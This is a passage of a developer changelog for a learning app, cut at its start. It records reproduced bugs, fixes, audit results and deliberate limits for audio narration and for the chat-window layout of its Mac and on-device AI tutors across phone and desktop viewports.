  then said chapter 2 "changed since you stopped".
- After a pronunciation override for a word in the saved sentence, resume
  fell back to the section start (1/107 for a place at 6/107). The snippet is
  saved after overrides apply, so it no longer matched. Main resumed exactly.
- A position that fell back to its section still announced "Narration
  resumed from your last position."
- On main too, one long bookmark widened the narration sheet to 711 px of
  scroll in 375 px at 393 px, which put Delete at x 720. The grid's single
  column took the snippet's unwrapped width.
- On main too, a stored bookmark list holding `null` crashed the Reader.

The fixes:

- `playIndex` checks the sleep deadline before the natural completion. The
  Reader announces "Continuing narration" only once the next chapter's
  `speak()` returns true.
- A tap on a paused player (Resume, Next, Previous or a section skip) re-arms
  a lapsed deadline.
- The Reader writes positions and bookmarks only for the lecture whose queue
  it started.
- `locatePosition` keeps the saved index when the queue has the saved length
  and the same section there. The section fallback says "This lecture changed
  since you stopped, so narration resumes at the start of “…”."
- The bookmark list has one `minmax(0, 1fr)` column.
- The bookmark reader drops entries that are not objects.

How each is now checked:

- `audit:audio` adds six cases and one assertion: a deadline passing in the
  last sentence, a deadline passing while the next chapter loads, Next and
  Previous paused past the deadline, browser Back during narration, a real
  pronunciation override through Settings after stopping, a long bookmark at
  393 px and at 320 px with 200% text, and the section-fallback toast in
  "positions relocate after an edit". Against 5095726:

  ```
  - positions relocate after an edit: a section fallback announced “”
  - sleep timer lapsing in a chapter's last sentence: the playlist opened #/read/notes/part-01-foundations/02-problem-framing-and-objectives.md after the sleep deadline passed
  - sleep timer lapsing while the next chapter loads: chapter 2 was announced as continuing although nothing played: “Continuing narration: Chapter 2 — Problem Framing and Objectives”
  - Next and Previous while paused past the sleep deadline: Next on a player paused past the sleep deadline ended narration
  - browser Back during full-lecture narration: chapter 1's narration position was saved under chapter 2: {"v":2,"index":4,"total":107,"snippet":"A route planner may use graph search, a fraud product may co","section":"1. Intelligence as a system property"}
  - pronunciation override after stopping: stopped at 6 (“checks, and ordinary software.”), then overriding “checks” resumed at Full lecture · 1/107: “Chapter 1 — The AI/ML Mental Model”
  - a long audio bookmark on a phone: at 393 px and 100% text the narration sheet scrolls sideways: {"scrollWidth":711,"clientWidth":375,"deleteRight":719.703125,"viewport":393}
  ```

  Against main (57fb5cf) the new cases fail too:

  ```
  - sleep timer lapsing in a chapter's last sentence: the playlist opened #/read/notes/part-01-foundations/02-problem-framing-and-objectives.md after the sleep deadline passed
  - sleep timer lapsing while the next chapter loads: narration outlived the sleep deadline into chapter 2
  - Next and Previous while paused past the sleep deadline: Next on a player paused past the sleep deadline ended narration
  - browser Back during full-lecture narration: chapter 1's narration position was saved under chapter 2: 4
  - pronunciation override after stopping: Waiting failed: 5000ms exceeded
  - a long audio bookmark on a phone: at 393 px and 100% text the narration sheet scrolls sideways: {"scrollWidth":711,"clientWidth":375,"deleteRight":719.703125,"viewport":393}
  ```

  The pronunciation case times out on main because main stores bare
  integers. Main resumed that sentence exactly, so the case covers a problem
  the branch introduced.
- Unit tests: `narrationPositions.test.mjs` adds "a reworded sentence in a
  queue of the same length keeps its index". Against 5095726 it returned
  `{ index: 3, how: 'section' }`. `audioBookmarks.test.mjs` stores
  `[null, 5, "x", …]`, which threw `Cannot read properties of null (reading
  'id')` on 5095726 and on main. One existing assertion changed on purpose.
  "The sentence itself was rewritten, but its section survives" now also
  grows the queue by one chunk, so it still expects the section fallback,
  because a rewrite that keeps the length now keeps the index. The new test
  covers that case.

Not changed: with `localStorage` blocked outright (reading the accessor
throws, as Safari's Block All Cookies does), both main and this branch fail
at startup, before any narration code runs. A probe that replaces
`window.localStorage` with a throwing getter shows "Lumen could not render
this screen" at `#/home` and at chapter 1 on both builds. That app-shell hardening is
separate work. DEVICE_TESTING.md now tells the storage-failure device step to
use write failures (Private Browsing or full storage), not blocked storage.

Gate: `npm run check` passed (`audit:ai` 560/560, `audit:ai-eval` 27 cases,
hit@1 0.913). The startup entry is 716,654 bytes and the route screens
895,621 bytes (budgets 750,000 and 900,000). The full `npm run
check:browser` passed all 13 suites on the first attempt with no retries,
at a load average of about 11–12. Before that run, `audit:audio` also passed
alone with `LUMEN_BROWSER_RETRIES=0`. Two assertions in one of its new cases
were then swapped so each build fails with an accurate message, and the full
run used that final version.

## Bugs reproduced on 2026-09-28: the Mac tutor's chat window does not fit the screen (#93)

The chat-window audit of 2026-09-28 and its verification measured the Mac
tutor with a mocked model at 19 viewports. The new chat-fit checks in
`audit:ai-ui` (`LUMEN_AI_UI_CASES=chat-fit` runs them alone) collect every
failure before they report, and against main (e2f7997) they failed 67 ways:

- At 1280×720, 1366×768, 1225×671, 1180×820 and 1024×768, with five saved
  answers, the page scrolled 517–681 px as well as the conversation. The
  sticky composer covered the conversation's lower part, the conversation
  opened at its oldest turn, and the Evidence column set the row height,
  leaving a dead band of 22–170 px under the conversation (754 px at
  1280×720 with 200% text). Even at the page end the conversation stayed
  partly under the top bar or the composer, with the engine notes open, at
  200% text and on a first visit.
- Phones opened with the question box holding the mode's question, so the
  dock was 162 px tall (240 px on a first visit) and at 393×852 the
  suggested starts sat behind it. At 200% text the dock sat under the
  taller bottom navigation (its bottom at 775 against 755 at 393×852), and
  at 320×568 with 200% text the question box and Send were off screen. A
  saved conversation opened at its oldest turn, and at the page end the
  dock rose 32 px and opened a 40 px band above the navigation (50 px at
  820×1180).
- At 852×393 a saved conversation opened at the top, following left the
  newest 57 px behind the navigation, and Jump to latest rendered at
  y = −7,613.
- Following stopped on Send: Chrome's scroll anchoring moved the page (or
  the conversation) up when the new turn was added, the tutor read that as
  the learner scrolling back, and the answer streamed off screen. It is a
  race: in one run on main the first of three sends failed at both 393×852
  and 1280×720, and in six later runs none did, so the checks also assert
  that scroll anchoring is off on the tutor's page and conversation (it was
  `auto` on both).
- There was no keyboard handling: with a stand-in visual viewport 320 px
  shorter, the dock stayed behind the keyboard and the navigation stayed.

Fix:

- 981 px and wider, Mac engine only (`.ai-page:has(> .ai-learning-studio[data-ai-engine="mac-local"])`,
  so On-device Lite keeps its page until #94): the page is one column as
  tall as the room under the top bar. The conversation and the Evidence
  column each scroll on their own in one row, so there is no dead band, and
  the composer sits in flow under them. The page h1 is visually hidden and
  stays the page's heading. The header, the session statistics (now beside
  the title), the ready line, the engine picker and the mode tabs are
  compact, and the mode description and the "Your question" label remain
  only as accessible descriptions. Between 981 and 1079 px Grounding sits
  above the conversation, in a panel capped at min(40dvh, 320 px) when open.
- When the chrome would leave the conversation less than min(260 px, 40%
  of the screen), the page scrolls, with the composer still docked,
  instead of squeezing the conversation into a slit. (Since the review
  follow-up below, the page is then the only scroller:
  `html[data-ai-page-scroll]` replaced a measured `--ai-column-min`
  column height that kept the conversation scrolling inside the page.) That covers
  Grounding open at 1024×768, 200% text, the engine notes and a short
  window. 1280×720, 1366×768, 1180×820 and larger fit without page scroll
  with 50–90 px to spare. 1225×671 and 1024×768 fit with 1–6 px to spare,
  so the audit accepts either a fit or this fallback there: a wider font
  (Linux CI) or a wrapped mode tab can tip them over. The mode tabs wrap.
- Below 981 px the page stays the only scroller (#57). The new
  `src/hooks/useTutorDock.js` measures the top bar, the bottom navigation,
  the dock and an on-screen keyboard. It publishes `--ai-top`,
  `--ai-nav-space`, `--ai-dock-bottom` and `--ai-composer-space`, and
  switches the wide-screen fallback above. The dock and the page-end padding sit on the measured
  navigation, so the dock no longer slides under larger text or rises at
  the page end. A dock that would overlap the navigation because the tutor
  starts too far down stays in the page flow until it fits again. The hook
  takes the composer, the question box and, optionally, the conversation,
  so On-device Lite can reuse it (#94).
- The question box starts empty. The mode's question is its one-line
  placeholder, and "Use suggestion" puts it in the box in one tap. Switching
  modes clears a mode question that was never edited. The phone dock is
  114 px on first open. The first-visit permission card is tighter but
  keeps its words, "Use suggestion" appears once it is ticked, and an empty
  box on a first visit still names the permission as the reason Send is off.
- Following, revealing an answer and the "at the latest" check allow for
  the navigation, and in landscape Jump to latest is fixed just above it. A
  saved conversation opens at its latest turn, except while an Ask AI
  excerpt or a prepared question is being placed, and stays there while
  math and diagrams render, until the learner scrolls. If the server's
  check then asks for pairing, the page returns to the tutor's top, where
  the form is; with AI off the conversation stays at its latest turn, since
  it can still be read. Without the pairing rule, a phone opened past the
  pairing form, and in the full `audit:ai-ui` run a later scroll
  re-rendered the form while the audit typed the code (it failed at the
  pairing step in four of five runs until this was fixed).
- `overflow-anchor: none` on the Mac tutor's page and conversation.
- While the question box has focus and a `visualViewport` resize shows an
  on-screen keyboard (more than 120 px), the dock rises above it and the
  bottom navigation hides; both return on blur.

Behaviour changed on purpose, with its assertions updated. The box no
longer opens, or switches modes, holding the mode's question, so
`audit:ai-ui` taps "Use suggestion" before its Quiz, Flashcards and
open-lesson Explain sends and expects the Socratic start prompt as the
empty box's placeholder after a reveal. Navigating to the tutor now opens a
saved conversation at its latest turn, so on that one step
`viewport_scrolling_audit` checks that the conversation's end sits just
above the question box instead of the page top; its other top-of-page
checks are unchanged.

Deliberate limits, not bugs:

- At 375×667, 320×568 and with the iPhone standalone insets the welcome
  still starts partly under the dock at the page top (114, 94 and 85 px);
  the page scrolls to it. The audit asserts the box and Send in view and
  the dock on the navigation there, not the welcome.
- Landscape phones (at most 480 px tall) keep the composer in the page flow
  by design, so the question box is visible at the page end, not on first
  open.
- The engine picker was compacted, not folded into the tutor header.
- `interactive-widget` was not added to the viewport meta: Safari has not
  shipped it, and `resizes-content` would resize every screen on Android
  while typing.
- The keyboard handling is checked with a stand-in visual viewport only; it
  still needs a physical iPhone. So does the one-line placeholder: Chrome
  keeps it on one line and clips it without an ellipsis; if Safari wraps
  it, the empty box still stays one line tall (its height ignores the
  placeholder) and shows the top of the second line. The note above about
  On-device Lite's docked composer is left for #94.

Evidence:

- The chat-fit checks pass on this branch and fail on main as described.
  They cover five wide viewports with five saved answers (no page scroll
  where it fits, one scroller, at least min(260 px, 40%) of conversation,
  no dead band, the Evidence column scrolling inside the workspace, the
  composer clear of the conversation, the box and Send in view, opening at
  the latest turn, no cut-off mode tab, the page heading). They also cover
  Grounding open at 1024×768, the engine notes at 1280×720, 200% text and a
  first visit at 1280×720 (no slit, box and Send in view, the conversation
  uncovered at the page end). On 393×852, 375×667, 320×568, both at 200%
  text, a 393×852 first visit and 820×1180 they check the dock on the
  navigation, the empty box with its placeholder, one scroller, a one-line
  dock with the starts clear of it at 393×852, opening at the latest turn
  above the dock, and the dock where it docks at the page end. At 852×393
  they check opening at the latest turn, following above the navigation,
  Jump to latest in view and the composer above the navigation at the end.
  Following on Send runs three times each at 393×852 and 1280×720, each on
  a fresh visit; the stand-in keyboard runs at 393×852; and a pairing
  server with a saved conversation keeps the pairing form in view.
- Measured with the fix and five saved answers, each with no page scroll:
  conversation 315 px at 1280×720 (main: 35 px readable, 562 px of page
  scroll), 333 at 1366×768, 349 at 1180×820, 266 at 1225×671, 261 at
  1024×768 and 675 at 1920×1080.
- Gate on the final tip: `npm run check` passed (`audit:ai` 542/542, AI
  eval 27 cases, hit@1 0.913). The startup entry is unchanged at 715,643
  bytes. Route screens are 896,782 bytes of the 900,000 budget, 4,954 more
  than main's 891,828 (the hook, the fit rules and the suggestion), which
  leaves 3,218 bytes for #94. `npm run check:browser` passed all 13 suites
  on the first attempt with no retries (`audit:ai-ui` 165 s,
  `audit:responsive` 434 layout and 367 control checks, `audit:a11y` 57 axe
  runs). Earlier runs on this branch, with other agents' gates on the same
  machine, needed one retry of `audit:phone-ai-ui` (Lite's Jump to latest
  timing; Lite's code and styles are untouched here) and hit the pairing
  failure described above.

## Bugs reproduced on 2026-09-28: On-device Lite's question box is below the fold (#94)

The 2026-09-28 chat-window audit found that On-device Lite had no sizing
model at any screen size. The new chat-fit checks in `audit:phone-ai-ui`
(`LUMEN_PHONE_AI_UI_CASES=chat-fit` runs them alone) collect every failure
before they report. They open the app itself (`LUMEN_URL` when set) for
the first open, before any model download. For a loaded model and an
earlier conversation they use the fixture, which now renders the tutor
inside the app's top bar, page, engine picker and bottom navigation
(`?shell`, `?loaded`, `?history=N`). Against main (e2f7997, with
`LUMEN_URL` on its build) they failed 56 ways:

- First open at 320×568, 375×667, 393×852, 430×932, both 200% text sizes
  and 1280×720: the top of the question box was 1,019–4,944 px below the
  fold. It sat in a static form 432–634 px tall (955 and 1,226 px at
  200% text), holding the Depth and Answer length selects, the web
  toggle, a label, a four-row box, a footer and the send text.
- There was no dock or Options control: at the page end the static form
  ended 31 px above the navigation (3 px at 200% text) and moved with the
  page.
- The engine card showed its copy, five model facts and both privacy
  notes above the chat. That made it 986–1,266 px on phones, 2,725 and
  3,323 px at 200% text and 645 px at 1280×720. With the model loaded it
  was still 816 px at 393×852.
- A conversation from earlier in the session opened at its oldest turn
  (393×852, 320×568, 393×852 at 200% text, 852×393, 1280×720), and the
  tutor's page kept scroll anchoring on.
- A question sent at 393×852 was not shown above the composer.
- A stand-in on-screen keyboard neither moved the form nor hid the
  navigation.

Fix:

- The composer is a dock like the Mac tutor's, measured by the same
  `useTutorDock` hook. It is sticky just above the bottom navigation
  (`--ai-nav-space`), or above an on-screen keyboard with the navigation
  hidden, and at `max(12px, safe area)` from the bottom on wide screens.
  It holds a one-line question box that grows to about six lines, with
  Send (its label visually hidden below 720 px), and a row with Options,
  "Use suggestion" and the character count. It stays in the page flow
  where it would crowd the screen and on landscape phones up to 480 px
  tall. It is 118 px at 320–430 px wide.
- Depth, Answer length and the web fallback moved into an "Options"
  `TutorSheet`. Their labels, disabled rules and markup did not change.
  The send notes (streaming or structured output, retrieval at send time
  or the pre-fit source characters) moved into the sheet. The Options
  button reads "web on" while the fallback is allowed.
- The box starts empty, with the mode's question as its one-line
  placeholder and "Use suggestion" once the model is loaded. Switching
  modes clears an unedited suggestion. The reason Send is off is linked
  from Send and drawn once there is text in the box.
- The engine card keeps only what the next step needs. On first run that
  is the badge, the download approval (its full wording) and Download &
  load, 324 px at 393×852. Once the model is loaded it is one line (the
  model and its size, 710 MB), 72 px, with Manage. Details or Manage open
  the copy, the facts, device notes, the privacy notes, and Release memory
  and Clear model files. The disclosure's summary sits beside the heading
  and takes its own row when opened. The card's icon is hidden up to
  480 px, since the tutor header shows the same mark just above.
- A conversation from earlier in the session opens at its latest turn,
  just above the dock, and stays there while the card and the answers
  settle, until the learner scrolls. A question from another screen is
  focused in the box instead, in place when the box is docked.
- A question sent from the dock is scrolled into view above it, with its
  progress and Cancel (one scroll; answers are not followed as they
  stream, and Jump to latest remains).
- Jump to latest sits 10 px above the dock or the navigation, whichever
  is higher. The "at the latest" check and the jump itself allow for the
  dock.
- Page rules, in styles.css like #93's: scroll anchoring is off on the
  tutors' page for both engines. On phones up to 740 px the page heading
  is visually hidden and the engine picker compact for both engines
  (#93 did this for the Mac tutor only). Lite's page-end padding is the
  dock's offset, so the dock does not rise at the page end.
- Wide screens keep On-device Lite's page layout: the page grows with the
  tutor (the Mac tutor's fixed-height column stays scoped to the Mac
  engine), and the dock keeps the box on screen.
- `TutorSheet`'s head and foot are plain boxes. As `header` and `footer`
  under `body` they made a second banner landmark: with Lite's Options
  open, axe reported `landmark-no-duplicate-banner` and `landmark-unique`
  in all three themes at both widths. `audit:a11y` now opens On-device
  Lite, its Options sheet and the card's details in every theme and width
  (18 more axe runs). It fails six times each way with the old sheet.

Budget: the quiz, flashcard and study-plan views, and their styles, moved
to a lazily loaded `PhoneTutorResults` chunk (6,499 bytes of script and
2,770 of CSS). The tutor loads it when the model loads, when a structured
mode is chosen, or when the conversation holds a structured answer. The
Mac tutor's quiz views already load this way. Like the WebLLM runtime,
the chunk is cached by the service worker on that first online use, so a
model that can run offline finds it there. If it cannot load, the answer
shows "This view could not load" (since the review follow-up below, with
Reload rather than a Try again that could not work). Route screens are 892,595
bytes: 7,405 under the budget, 767 more than main and 4,187 fewer than
#93's tip.

Behaviour changed on purpose, with its assertions updated. The main
`audit:phone-ai-ui` flow no longer finds the Explain question in the box
after the model loads. It now asserts that Send is off with an empty box,
then taps Use suggestion, and does the same after switching to Flashcards.
The web toggle, the Answer length select and their checks are reached
through Options (`withOptions`). Send is `.phone-tutor__send`, since the
send row now holds the box. The checks and their messages are unchanged,
and the moved selects are also measured at 44 px inside the sheet.

Deliberate limits, not bugs:

- At 375×667 and 320×568, and on first run at 393×852, the welcome starts
  under the dock at the page top. The page scrolls to it. The first-run
  card leaves no room, since the download approval keeps its full wording.
  The checks assert that the box and Send are in view and that the dock
  sits on the navigation there. With the model loaded at 393×852 the
  welcome must clear the dock (27 px spare here; the check allows 40 px
  for wider fonts).
- On a page shorter than the screen (a loaded model and no conversation
  at 393×852) the dock rests just under the conversation, 29 px above the
  navigation instead of 8.
- Landscape phones keep the composer in the page flow, as the Mac tutor
  does.
- At 200% text the second meta button wraps, so the dock is 142–190 px. It
  stays docked because it takes under 60% of the room. (Fixed in the
  review follow-up below.)
- In the Contrast theme the mode label in a question bubble fails
  contrast (1.05:1), from the global `small` rule. It predates this change
  and is not in the audited states. (Fixed in the review follow-up below.)
- There is no streaming follow on On-device Lite: sending scrolls once, and
  Jump to latest brings back a streaming answer.

Evidence:

- The chat-fit checks pass on this branch against the Vite app, its
  production build (`LUMEN_URL`) and the gate's server, and fail on main
  as described.
- On first open at 320×568, 375×667, 393×852, 430×932, both 200% text
  sizes and 1280×720 they check that:
  - the box and Send are in view;
  - the dock sits on the navigation (sticky on wide screens), one line
    tall;
  - the card's facts and privacy notes are hidden;
  - there is no sideways scroll, and no overflow out of the page on wide
    screens;
  - one tap on Options shows Depth, Answer length and the web fallback,
    in view and at 44 px or more;
  - at the page end the conversation clears the dock and the dock sits on
    the navigation.
- With a loaded model at 393×852 they check the one-line card with
  Manage, Manage's two 44 px actions, the welcome clear of the dock, a sent
  question shown above the dock, and Jump to latest above the dock.
- With five earlier turns at 393×852, 320×568, 393×852 at 200% text,
  852×393 and 1280×720 they check opening at the latest turn above the
  dock (the navigation in landscape), scroll anchoring off, and the page
  end.
- The stand-in keyboard runs at 393×852.
- The dock must rest on the navigation only where the page is taller than
  the screen. Without WebGPU (as on Linux CI) the first-run card has no
  download approval and the page can be shorter.
- Gate on the branch tip: `npm run check` passed (`audit:ai` 542/542, AI
  eval 27 cases, hit@1 0.913). The startup entry is 715,605 bytes and the
  route screens 892,595 bytes. `npm run check:browser` passed all 13
  suites on the first attempt with no retries (`audit:phone-ai-ui` 47 s,
  `audit:ai-ui` 164 s, `audit:responsive` 434 layout and 367 control
  checks, `audit:a11y` 75 axe runs).

## Review follow-up on 2026-09-28: chat window fit (#93, #94)

Three review lenses (layout, code and behaviour) measured both engines at
20 viewports on the branch. Reproduced and fixed:

- Mac tutor, wide screens, a 10-line question typed over the latest of
  five answers. At 1280×720 the composer grew to 226 px and the column
  switched to its fallback: the page scrolled 63 px while the conversation
  still scrolled inside, 53 px of it sat under the composer and its end was
  87 px out of view. At 1440×900 the conversation shrank from 495 to
  377 px and its end went 120 px out of view. Now the column decision
  leaves the box's growth out, as the dock decision already did. A
  conversation that was at its end stays there when it shrinks. While the
  learner types, a page that scrolls moves up by the dock's growth. The box
  measured itself by collapsing to one line, which pulled a page at its end
  up by the box's height for good; the shared `fitQuestionBox` puts the
  page back. At 1280×720 the conversation is now 197 px with its end in
  view and no page scroll, and at 1440×900 it is 377 px with its end in
  view. Where the page scrolls (1024×768, 200% text) the end stays 13 px
  above the composer.
- The Mac fallback scrolled twice: at 1280×600 in every state (page
  37–155 px plus the conversation), at 1024×768 with Grounding open (page
  290 px, the conversation wholly under the composer at open) and at 200%
  text (page 84–163 px). The page is now the only scroller there, as on
  phones. `useTutorDock` sets `html[data-ai-page-scroll]`, with hysteresis,
  instead of publishing `--ai-column-min`. The conversation, the Evidence
  column and the Grounding panel then flow in the page under the sticky
  composer. When the layout switches, a conversation whose end was in view
  keeps it in view. After a window resize the page shows its end, the
  latest turn above the box, as the column did; Grounding or the engine
  notes opened by the learner stay in view. Without this, `audit:responsive`
  caught that resizing the window to 1225×450 left the page at its top with
  its end out of reach, since the switch lands a frame after the resize.
- The empty conversation's suggested starts were cut 9–21 px inside its
  box at 1024×768, 1225×671 and a 1280×720 first visit. The welcome is
  tighter at 981 px and wider.
- On touch tablets (coarse pointer, 981 px and wider) the compact chrome
  had 36, 28 and 34 px controls. The engine picker, the mode tabs, Refresh,
  Options and Use suggestion are 44 px there again. Fine pointers keep the
  compact sizes, so the column's room is unchanged on desktops.
- Reading back mid-answer from outside the conversation (PageUp, Home or
  ArrowUp with Options focused, or a wheel over the Evidence column) was
  undone in 3 of 31 runs. The tutor's own follow scroll landed just after
  the key, and its scroll event resumed following as if the learner had
  come back to the end. The tutor now marks its follow scrolls and does not
  resume on them. The rule predates #93; #93 made the race decisive,
  because the page no longer scrolls there.
- Reader Ask AI with a saved conversation opened it at its oldest turn.
  The open-at-latest hold skipped inserts, and consuming the insert ended
  the hold. With a docked box the conversation now opens at its latest
  turn with the excerpt in the box (on wide screens inside its own
  scroller, the page untouched). An undocked box is revealed instead, as
  before.
- At 200% text on phones the empty Mac dock was 52 px taller than main's
  (167 against 115 px), because Use suggestion took a row of its own. It
  now shrinks to its sparkle icon (its name unchanged) beside Options when
  the row is narrower than 12.5em of its own text (17.5em on Lite), so the
  dock is 115 px again.
- In the Contrast theme the suggested question (placeholder #333 on white)
  looked like typed text (#000). Both tutors' placeholders are italic
  there. The `text-overflow: ellipsis` on `::placeholder` never applied
  (Chrome computes `clip`) and is gone.
- On-device Lite kept the sent question in the dock. After each send the
  dock was 142 px at 393×852 (286 px at 200% text) and covered the new
  answer. An answered question now leaves the box, as in the Mac tutor; an
  error, Cancel or a declined search keeps it for Retry and editing.
- Lite dropped keyboard focus to the page for the whole generation after
  Enter, because the box was disabled (this predates #94). The box is now
  read-only while an answer runs, so focus stays in it, and Up-arrow
  recall is off meanwhile.
- Lite at 320×568 with 200% text: a long question typed at the page top
  pushed the dock 29 px behind the navigation, because the tutor's top
  held it. The page now scrolls by the growth while the learner types.
- Lite on wide screens: the dock covered the empty welcome at the page top
  (98–118 px). The page heading is now hidden on wide screens for both
  engines, and Lite's header and welcome are compact at every width. At
  1280×720, 1366×768 and 1440×900 the welcome text ends above the dock.
- Lite's answer actions (Copy, Save, Regenerate, Listen) overflowed
  sideways at 320 px and at 200% text, so the phone zoomed the page out to
  a 370 or 496 px layout viewport, with "On-device Lite" one letter per
  line. This predates #94. On phones the actions now take their own row
  under the label.
- Lite's "This view could not load. Try again" could never work: a browser
  keeps a failed module download for the life of the page, so Try again
  got the same failure without a request. The answer now says a reload
  shows the view and clears the on-device conversation, and offers Reload.
  An automatic reload, as `recoverableImport` does for screens, would
  clear the conversation without asking.
- The first-run engine card's Tab order went consent → Download & load →
  Details, back up to the card's top. The disclosure now follows the
  heading in the page.
- In the Contrast theme the mode label in Lite's question bubbles was
  1.05:1 (the global `small` rule on navy). It keeps the bubble's white.
- The open-at-latest hold, now `holdLatest` and shared by both tutors,
  releases its resize observer and window listeners when the learner
  scrolls or after 1.5 s, not only when the tutor unmounts.
- Audit precision: Clear model files is opened through Manage and clicked
  as a learner would, and Lite's `useSuggestion` checks that the box holds
  exactly the placeholder's question and that the button is gone.

Setup changed with the behaviour, assertions unchanged: the main
`audit:phone-ai-ui` flow re-sent the question left in the box after three
answers, and waited for an enabled Send as its "answer done" signal. It now
puts the same question back before those re-sends, and after the
strong-library answer it waits for a writable, empty box instead. Its Clear
model files step opens Manage and scrolls the button clear of the dock
before a real click.

Assertion changed on purpose: the chat-fit fallback cells (1225×671 and
1024×768, now also 1280×600) required the conversation to stay its own
scroller, pinned to its minimum height, inside the scrolling page. They
now require one scroller. When the page scrolls, neither the conversation
nor the Evidence column scrolls, the conversation opens at its latest turn
above the sticky composer, and its end clears the composer at the page
end. The Grounding-open and engine-notes states are checked the same way.
Where the page does not scroll, the column checks are unchanged.

Not changed, deliberate limits:

- Mac tutor, first visit at 320×568 with 200% text: the consent card
  keeps its full wording, so the dock (373 px) stays in the page flow and
  the box is reached by scrolling past it; nothing is covered. Main is the
  same (545 px, at 1,678 px down the page).
- Phone first opens at 375×667, 320×568, with iPhone standalone insets and
  at 200% text still start the welcome under the dock: Mac 88–243 px, Lite
  45–89 px, and none of it above the dock for Lite loaded at 375×667 and
  on a Lite first run at 393×852. Main had the conversation below the fold
  (0–6 px visible). The page scrolls to it; the chrome above it (engine
  picker, tutor header, ready line, mode, and on a first run the download
  approval) is what the learner uses first.
- Landscape phones (480 px tall or less): the box and Send are not on
  screen at open or after a send, as on main. The composer stays in the
  page flow there by design, and Jump to latest floats above the
  navigation. #93's "box and Send visible at every tested size" does not
  cover viewports 480 px tall or less.
- On-device Lite still has no streaming follow; Jump to latest brings
  back a streaming answer (5.7 KB of route budget is left).
- Phones, in-app navigation to a saved conversation: focus goes to the
  visually hidden page heading, as on every route (`audit:a11y` checks
  heading focus on navigation), while the view is at the latest turn. The
  first Tab moves to the engine picker at the top of the page.

Regression checks, each failing before the fix and passing after:

- `audit:ai-ui` chat-fit (`LUMEN_AI_UI_CASES=chat-fit`) adds 1440×900 and
  1280×600 to the wide cells, a long question at 1280×720, 1440×900,
  1024×768 and 1280×720 at 200% text, empty conversations at 1225×671,
  1024×768 and 1280×600, 44 px chrome on the touch cells, the Contrast
  placeholder, a read-back race made certain (Home dispatched from Options
  right after the tutor's follow scroll, before its scroll event), a real
  Home press after each 1280×720 follow run, Ask AI with five saved
  answers at 1280×720 and 393×852, and the empty dock at 200% text.
  Against this branch's build before the fix it failed 19 ways; against
  main (audit-dist) 68.
- `audit:phone-ai-ui` chat-fit (`LUMEN_PHONE_AI_UI_CASES=chat-fit`) adds the
  engine card's Tab order on every first open, the page width after
  answers at 320×568 and 393×852 at 200% text, sending with Enter
  (focus kept, question cleared, one-line dock), a long question at the
  page top at 320×568 with 200% text, the welcome above the dock at
  1280×720, 1366×768 and 1440×900, axe `color-contrast` over a
  conversation in Paper, Night and Contrast, and a failed view download
  whose action must reload. The fixture runs from source, so these ran
  against the pre-fix source with its build as `LUMEN_URL`: 17 failures.
- `src/lib/tutorDock.test.mjs` checks that `holdLatest` lets go of its
  observer and listeners when it stops and calls `onStop` once.

Gate on the final tip: `npm run check` passed (`audit:ai` 543/543, AI eval
27 cases, hit@1 0.913). The startup entry is 715,605 bytes. The route
screens are 894,581 bytes: 1,986 more than before the review, 5,419 under
the budget. `npm run check:browser` passed all 13 suites on the first
attempt with no retries (`audit:ai-ui` 189 s, `audit:phone-ai-ui` 64 s,
`audit:responsive` 434 layout and 367 control checks, `audit:a11y` 75 axe
runs). An earlier full run failed `audit:phone-ai-ui` (the setup change
above) and `audit:responsive` (the resize switch above) on both attempts.
Each was fixed and passed alone with `LUMEN_BROWSER_RETRIES=0` before the
final run.

## Second review follow-up on 2026-09-28: chat window fit (#93, #94)

An independent re-verification of the follow-up above found four defects
still open. The branch was first rebased onto main (57fb5cf: the themed
select #92, and the docs moved to `docs/guides/` and `docs/internal/`).
Lite's Depth and Answer length, which this branch moved into the Options
sheet, carry `ui-select` there with main's labels ("Standard (640)"),
since main removed their old skin. Reproduced against the rebased tip
(3727c96) and fixed:

- Mac tutor, wide column (1225×671, 1280×720, 1366×768, 1440×900), a
  question typed key by key over the latest of five answers: from the
  second line on, the conversation stopped 48, 96 and then 120 px short
  of its end, with the end 97 px hidden, and it stayed there after the box
  lost focus. `fitQuestionBox` measures the box by setting it to one line
  for a moment. That layout made the conversation taller, the browser
  clamped its scroll position, and the box's real height then left it
  short. The clamp's own scroll event recorded "not at the end", so the
  keep-at-end observer did nothing. The earlier check placed the whole
  draft in one go, which never measures a shorter box, so it passed. Now
  `fitQuestionBox` also takes the conversation. It puts the conversation
  back where it was, or at its end if it was at its end, and returns the
  position so the tutor treats that scroll as its own and not as the
  learner returning to the end.
- In the same column a 10-line draft shrank the conversation below its
  minimum of min(260 px, 40% of the window): to 148 px at 1225×671,
  197 px at 1280×720 and 245 px at 1366×768. `useTutorDock` now publishes
  `--ai-field-max`: the box grows only by whole lines the conversation can
  spare above its minimum, then scrolls inside. With the box at one line
  the conversation is 266 px at 1225×671, 315 px at 1280×720, 363 px at
  1366×768 and 495 px at 1440×900. With a long question the box is 1, 3,
  5 and 6 lines (48, 96, 144 and 168 px), and the conversation is 268,
  269, 269 and 377 px, its end in view. A draft still never switches the
  column into page scrolling.
- On-device Lite at 320×568 with 200% text: with a long question kept in
  the box, after it lost focus and the page went back to its top, the dock
  sat at 200–500 px against the navigation at 471 px, as it did for a
  question put in the box without focus. Only typing had been fixed. The
  undock rule left the box's growth out of its overlap test. That is still
  so while the box has focus, since the page scrolls instead. Once the box
  loses focus the growth counts, so near the top of the page that dock
  stays in the page flow, and it docks again further down (163–463 px at
  the page end). The rule is shared: the Mac tutor at 320×568 with 200%
  text, a kept draft and the page at its top had its dock 4 px above the
  navigation, where it keeps 8 px, and now stays in the flow there too.
- On-device Lite at 1225×671, model loaded, nothing asked: the dock (top
  541 px) cut the welcome heading (530–550 px) and hid its line
  (556–576 px). With the model loaded, at 981 px and wider, the gaps
  between the tutor's cards are 8 px (16 before). With a mouse, the mode
  tabs and the dock's Options and Use suggestion are 36 px, as in the Mac
  tutor's compact chrome; touch screens keep 44 px. The heading is now
  479–499 px and its line 505–525 px, above the dock at 549 px. A first run
  keeps its spacing: with the same compaction, the 1366×768 first run's
  welcome heading (629–649 px) would have been newly cut by the dock at
  646 px. As before, the first-run welcome waits under the download card
  at these heights, and the dock does not cut it.

Assertions changed on purpose:

- `audit:phone-ai-ui` first open at 1280×720 required every control in the
  Options sheet to be 44 px. After the rebase the sheet's selects are
  main's themed select, 40 px on a desktop by the #92 contract (44 px on
  phones and touch screens), so the rebased tip failed that check. A
  desktop select now needs 40 px; buttons still need 44 px.
- `audit:controls` measured Depth and Answer length in the old static
  composer, which this branch removed, so it timed out waiting for them.
